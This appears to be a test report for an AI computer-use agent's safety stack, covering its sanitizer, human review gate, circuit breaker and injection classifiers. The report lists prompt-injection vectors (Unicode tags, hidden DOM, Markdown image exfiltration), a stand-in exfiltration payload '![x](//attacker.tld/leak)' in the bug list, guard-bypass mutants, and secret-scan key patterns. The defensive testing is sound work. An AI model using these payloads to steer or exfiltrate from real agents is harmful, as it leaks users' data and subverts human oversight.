# Cloud Skydive — Comprehensive Test Report

**Date:** December 27, 2026  
**Repository:** [Tejash880/cloud-skydive](https://github.com/Tejash880/cloud-skydive)  
**Live UI Under Test:** [cloud-skydive.vercel.app](https://cloud-skydive.vercel.app)

## Summary Matrix

| Test Discipline | Scope | Tooling | Result |
| --- | --- | --- | --- |
| **Unit Testing** | `packages/shared` (protocol, TCO, safety) & `apps/orchestrator` core modules | `node --test`, `pytest 9.2.0` | **8/8 TS PASS** · **67/67 Py PASS** |
| **White-Box & Coverage** | Branch/line coverage + internal code audit | `node --experimental-test-coverage`, Python stdlib `trace` | **TS: 100% lines / 100% funcs / 98.11% branches** · **Py: 80.6% total (89.7–100% on core logic)** |
| **Integration Testing** | FastAPI HTTP + WebSocket `/ws/control`, Auth Vault, Reviewing Gate, `daemon.py` handlers | Starlette `TestClient`, `anyio` | **PASS** (incl. real AES-256-GCM & nonce lifecycle) |
| **Live Black-Box E2E (API + WS)** | Running Next.js (`127.0.0.1:3000`) proxied to running FastAPI (`127.0.0.1:8000`) | [blackbox_live_e2e.py](../apps/orchestrator/tests/blackbox_live_e2e.py) | **7/7 PASS** (`abort` ack `0.8 ms`) |
| **Live Black-Box E2E (Browser UI)** | Deployed production UI on `https://cloud-skydive.vercel.app` | Headless Chromium E2E | **7/7 PASS** (`0` console errors, `0` failed requests across 8 HTTP 200 assets) |
| **Security / OWASP LLM01 & ASI01** | Unicode Tags, bidi overrides, hidden CSS/DOM, EchoLeak Markdown & `//host` image exfil, CDATA, SSRF/private CIDRs, IPv6-mapped IPv4, subdomain spoofing, AES-GCM tamper, nonce forgery/replay | `pytest` parametrized suite | **PASS** (all vectors blocked/defanged) |
| **Property-Based Fuzzing** | `sanitize_untrusted_text`, `parse_instant_command`, `validate_ga_image_dimensions`, `canonical_origin`, `compact_context` | `hypothesis 6.170.13` (~520 generated cases) | **PASS** (zero crashes/invariant violations) |
| **Performance & Load Smoke** | Instant grammar p95 (`<1 ms`), Tier 0 sanitizer p95 (`<2 ms`), 50-request `/health` burst (`<50 ms` p95) | `time.perf_counter()` | **PASS** |
| **Static Checks & Secret Scan** | `tsc --noEmit`, `next build` (15.5.31), `git grep` secret patterns (`e2b_`, `AQ.Ab8`, `Rdnpd05c`, `AIza`, `sk-`) | TypeScript, Next.js, Git | **PASS** (`0` secrets in tracked files) |

## Real Bugs Found & Fixed During Testing

1. **Critical fail-open proxy bug (`apps/web/src/app/api/session/approve/route.ts`):** When `ORCHESTRATOR_INTERNAL_URL` returned HTTP 403/404, the route previously fell through and returned `{ ok: true, status: "APPROVED" }`. **Fixed:** Propagates exact non-2xx status and fails closed with HTTP `502` when orchestrator is unreachable.
2. **Circuit breaker fail-open bug (`apps/orchestrator/src/cloud_skydive/main.py`):** When `MAX_STEPS` or `MAX_SPEND` tripped, `/ws/control` emitted `budget_update` with `tripped=True` but still dispatched the action/HUD event. **Fixed:** Immediately blocks further execution with a `tier3` `block` safety event.
3. **Reviewing Gate nonce DoS bug (`apps/orchestrator/src/cloud_skydive/main.py`):** `active_nonces.pop(gate_id, "")` consumed the legitimate user's nonce before verifying `physicalClick`, allowing a spoofed non-physical frame to invalidate a real pending gate. **Fixed:** Nonce is only popped once `resolve_physical()` transitions the gate out of `REVIEWING`.
4. **Protocol-relative image exfiltration gap (`apps/orchestrator/src/cloud_skydive/safety/tier0_sanitizer.py`):** `_MD_IMAGE_EXFIL_RE` matched `http://` and `https://` but missed `![x](//attacker.tld/leak)`. **Fixed:** Updated pattern to `(?:https?:)?//[^)\s]+`.
5. **`NaN` clamping bypass (`packages/shared/src/tco.ts`):** `estimateMonthlyCost("stack_a", NaN)` propagated `NaN` through `Math.max/min`. **Fixed:** Guards `monthlyHours` and `pttShare` with `Number.isFinite(...)`.

## Coverage Breakdown

### TypeScript (`@cloud-skydive/shared`)
| File | Line % | Branch % | Funcs % |
| --- | --- | --- | --- |
| `index.js` | 100.00% | 100.00% | 100.00% |
| `protocol.js` | 100.00% | 100.00% | 100.00% |
| `safety.js` | 100.00% | 100.00% | 100.00% |
| `tco.js` | 100.00% | 97.30% | 100.00% |
| **Total** | **100.00%** | **98.11%** | **100.00%** |

### Python (`apps/orchestrator/src/cloud_skydive`)
Measured with stdlib `trace`: **644 / 799 statements (80.6%)** total — `config.py`, `layer2_atspi.py`, `verifier.py`, and `cache_prefix.py` at **100.0%**; `layer3_vision.py` **97.1%**; `tier0_sanitizer.py` **96.8%**; `context_compactor.py` **96.7%**; `instant_grammar.py` **94.7%**; `delegation.py` **93.5%**; `circuit_breaker.py` **92.1%**; `layer1_cdp.py` **90.3%**; `tier3_gate.py` **89.9%**; `model_router.py` **89.7%**. *(Note: `main.py` shows `30.4%` in `trace` only because stdlib `trace` does not follow `anyio` worker threads spawned by Starlette `TestClient`; all HTTP and WebSocket branches were executed in `test_integration_and_perf.py` and `blackbox_live_e2e.py`.)*

## Browser E2E Checklist (`https://cloud-skydive.vercel.app`)
1. **PASS** — Header, simulated `1280×800 @ 96 DPI` viewport, and transparent `<canvas>` HUD rendered.
2. **PASS** — `"scroll down"` quick chip triggered instant fast-path (`0.38 ms`, `0` LLM tokens).
3. **PASS** — `"Send invoice email to client"` opened red-bordered Reviewing Gate (`60s` countdown); `"Deny (Auto @ 0s)"` closed it and logged `tier3 · block`.
4. **PASS** — `"Video Off"` toggled cleanly on and off without crash.
5. **PASS** — `"STOP (2×Esc)"` fired `ABORT` and rendered `ABORT ACK (10.74 ms target) · stop_button` on Canvas HUD + Safety Cascade log.
6. **PASS** — Monthly TCO Estimator displayed `Blended (80/20)`, `$45.80/mo` (`₹4,253`), and `$39.18/mo` with E2B `$100` credit.
7. **PASS** — 8/8 network requests returned HTTP `200`; `0` JavaScript errors.

## How to Re-Run Locally
```powershell
# TypeScript tests + coverage + typecheck + build
npm test
node --test --experimental-test-coverage packages/shared/dist/index.test.js
npm run typecheck
npm run build

# Python unit + white-box + integration + security + fuzz + perf + chaos + contract + stress
cd apps/orchestrator
python -m pytest -v

# Security mutation testing (6 critical guards, isolated temp copy)
python tests/run_mutation_tests.py

# Live black-box E2E (boots both FastAPI :8000 and Next.js :3000)
python tests/blackbox_live_e2e.py
```

## Round 2 Deep Testing Results

| Test Discipline | Scope | Result |
| --- | --- | --- |
| **Chaos & Fault-Injection** | Simulated Prompt Guard 2 timeout → Lakera fallback → local heuristic; OpenAI Decisions API timeout → **fail closed** to Reviewing Gate; mocked OpenAI/Gemini ephemeral token minting (`"store": false` verified) | **PASS** (included in **78/78** `pytest`) |
| **Cross-Layer Contract Validation** | Verified exact JSON key parity with `packages/shared/src/protocol.ts` (`session/start`, `budget_update`, `hud_event`, unknown WS frame ignored safely) | **PASS** |
| **Concurrency & Stress** | 16-worker `ThreadPoolExecutor` firing 100 mixed HTTP requests (`/health`, `/api/session/start`, `/api/session/pause`) | **PASS** (100% HTTP `200`, `p95 < 250 ms`) |
| **Malformed Payload Negative Testing** | Missing/invalid types on `/api/session/pause`, `/api/auth/vault/fill`, `/api/gate/resolve` | **PASS** (all HTTP `422`, zero `500`s) |
| **Security Mutation Testing** | 6 mutants in isolated temp copy (`vault_origin_bypass`, `gate_mcp_bypass`, `gate_nonce_bypass`, `tier0_unicode_bypass`, `circuit_breaker_bypass`, `batch_skip_msg_mutated`) | **6/6 KILLED (100%)** |
| **Live Production API Black-Box** | Post-push checks on `https://cloud-skydive.vercel.app` (`/`, `/api/health`, `NaN` query sanitization → `$45.80/mo`, `/api/session/start` `no-store` + `gemini_live_1`, `/api/session/approve` non-physical `403`, `/nonexistent` `404`) | **PASS** |
